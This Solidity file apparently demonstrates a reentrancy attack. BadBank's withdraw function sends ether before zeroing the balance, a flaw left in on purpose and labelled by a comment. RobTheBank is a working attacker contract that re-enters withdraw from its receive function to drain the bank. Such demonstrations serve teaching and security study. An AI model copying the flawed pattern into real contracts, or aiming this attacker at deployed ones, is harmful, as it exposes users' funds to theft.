// SPDX-License-Identifier: AGPL-3.0-or-later
pragma solidity 0.8.28;


import {Address} from "@openzeppelin/contracts/utils/Address.sol";

contract BadBank {
    using Address for address;
    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }
    
    function withdraw() public {
        uint256 balance = balances[msg.sender];
        Address.sendValue(payable(msg.sender), balance);  //Vulnerable point: interaction before effect
        balances[msg.sender] = 0;  // Effect happens after interaction
    }
}

contract RobTheBank {
    BadBank public bank;

    constructor(address _bank) {
        bank = BadBank(_bank);
    }
    
    // Function to start the attack
    function rob() public payable {
        // The attacker must first deposit some either to establish a balance
        require(msg.value > 0, "Need initial deposit to start the attack");
        bank.deposit{value: msg.value}();
        // Start the withdrawal process
        bank.withdraw();
    }

    // The receive function is called when the contract receives ether
    receive() external payable {

        // If the bank still has a balance and we have a balance there,
        // call withdraw() again
        if (address(bank).balance >= msg.value) {
            bank.withdraw();
        }
    }
}
